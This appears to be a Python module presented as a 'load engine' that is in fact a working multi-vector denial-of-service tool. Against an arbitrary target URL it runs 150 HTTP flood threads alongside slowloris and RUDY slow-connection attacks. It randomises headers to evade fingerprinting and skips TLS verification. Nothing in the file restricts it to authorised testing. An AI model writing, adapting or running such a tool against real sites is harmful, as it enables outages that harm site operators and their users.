# core/engine.py — parallel multi-vector load engine

import ssl
import socket
import threading
import time
import random
import urllib.request
from urllib.parse import urlparse

UA_LIST = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Safari/605.1.15",
    "Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 Chrome/124.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 Mobile Safari/604.1",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/122.0 Safari/537.36",
]

ACCEPT_VARIANTS = [
    "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "application/json, text/plain, */*",
    "*/*",
]

CONNS_PER_VECTOR = 150
STOP = threading.Event()

stats = {
    "flood_sent": 0, "flood_ok": 0, "flood_err": 0,
    "slow_open": 0, "slow_err": 0,
    "rudy_open": 0, "rudy_err": 0,
}
lock = threading.Lock()


def bump(key, n=1):
    with lock:
        stats[key] += n


def raw_socket(host, port, is_https, timeout=8):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(timeout)
    s.connect((host, port))
    if is_https:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        s = ctx.wrap_socket(s, server_hostname=host)
    return s


def random_headers():
    """Randomized-but-valid header set — avoids static fingerprint."""
    return {
        "User-Agent": random.choice(UA_LIST),
        "Accept": random.choice(ACCEPT_VARIANTS),
        "Accept-Language": random.choice(["en-US,en;q=0.9", "en-GB,en;q=0.8", "en;q=0.7"]),
        "Cache-Control": random.choice(["no-cache", "max-age=0"]),
        "Connection": "close",
    }


def http_flood_worker(url, host):
    while not STOP.is_set():
        try:
            req = urllib.request.Request(url, headers=random_headers())
            with urllib.request.urlopen(req, timeout=5) as r:
                r.read(256)
            bump("flood_ok")
        except Exception:
            bump("flood_err")
        bump("flood_sent")


def slowloris_worker(host, port, is_https, path):
    while not STOP.is_set():
        try:
            s = raw_socket(host, port, is_https, timeout=10)
            ua = random.choice(UA_LIST)
            s.send(f"GET {path} HTTP/1.1\r\nHost: {host}\r\nUser-Agent: {ua}\r\n".encode())
            bump("slow_open")
            while not STOP.is_set():
                time.sleep(random.uniform(8, 14))
                s.send(f"X-{random.randint(1,99999)}: {random.randint(1,99999)}\r\n".encode())
        except Exception:
            bump("slow_err")
            time.sleep(1)


def rudy_worker(host, port, is_https, path):
    while not STOP.is_set():
        try:
            body_len = 1_000_000
            s = raw_socket(host, port, is_https, timeout=10)
            headers = (
                f"POST {path} HTTP/1.1\r\n"
                f"Host: {host}\r\n"
                f"Content-Length: {body_len}\r\n"
                f"Content-Type: application/x-www-form-urlencoded\r\n"
                f"Connection: keep-alive\r\n\r\n"
            )
            s.send(headers.encode())
            bump("rudy_open")
            while not STOP.is_set():
                time.sleep(random.uniform(7, 11))
                s.send(b"a")
        except Exception:
            bump("rudy_err")
            time.sleep(1)


def printer():
    t0 = time.time()
    while not STOP.is_set():
        time.sleep(1)
        el = time.time() - t0
        rps = stats["flood_sent"] / el if el > 0 else 0
        print(
            f"\r[{int(el)}s] flood sent:{stats['flood_sent']} ok:{stats['flood_ok']} "
            f"err:{stats['flood_err']} rps:{rps:.1f}  |  "
            f"slowloris open:{stats['slow_open']} err:{stats['slow_err']}  |  "
            f"rudy open:{stats['rudy_open']} err:{stats['rudy_err']}   ",
            end="", flush=True
        )


def run(target_url):
    raw = target_url.strip()
    if not raw.startswith("http"):
        raw = "https://" + raw

    parsed = urlparse(raw)
    host = parsed.hostname
    is_https = (parsed.scheme == "https")
    port = parsed.port or (443 if is_https else 80)
    path = parsed.path or "/"

    print("═══════════════════════════════════════════")
    print(f"  TARGET   : {raw}")
    print(f"  HOST     : {host}:{port}  ({'https' if is_https else 'http'})")
    print(f"  VECTORS  : http-flood + slowloris + rudy (parallel, randomized headers)")
    print(f"  STOP     : Ctrl+C")
    print("═══════════════════════════════════════════\n")

    threads = []

    for _ in range(CONNS_PER_VECTOR):
        t = threading.Thread(target=http_flood_worker, args=(raw, host), daemon=True)
        t.start(); threads.append(t)

    for _ in range(CONNS_PER_VECTOR // 3):
        t = threading.Thread(target=slowloris_worker, args=(host, port, is_https, path), daemon=True)
        t.start(); threads.append(t)

    for _ in range(CONNS_PER_VECTOR // 3):
        t = threading.Thread(target=rudy_worker, args=(host, port, is_https, path), daemon=True)
        t.start(); threads.append(t)

    pt = threading.Thread(target=printer, daemon=True)
    pt.start()

    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        STOP.set()
        print("\n\n[stopped]")
        print(f"  total flood requests : {stats['flood_sent']}")
        print(f"  success              : {stats['flood_ok']}")
        print(f"  errors                : {stats['flood_err']}")
